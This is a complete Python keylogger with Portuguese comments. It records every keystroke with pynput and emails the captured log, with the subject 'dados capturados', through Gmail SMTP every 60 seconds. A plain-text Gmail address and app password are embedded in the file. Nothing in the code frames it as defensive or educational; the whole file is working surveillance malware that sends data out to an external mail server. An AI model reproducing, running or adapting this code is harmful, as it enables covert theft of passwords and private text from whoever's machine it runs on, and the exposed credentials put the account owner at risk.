from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# CONFIGURAÇÕES DE EMAIL

EMAIL_ORIGEM = "pereirajhonatan217@gmail.com"
EMAIL_DESTINO = "pereirajhonatan217@gmail.com"
SENHA_EMAIL = "rgjh fvnw sben gztx"


def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "dados capturados"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print ("Erro", e)
    
    log = ""

    #agendar envio
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log+=""
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.backspace:
            log+="[<]"
        else:
            pass 
# Inciar keylogger
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
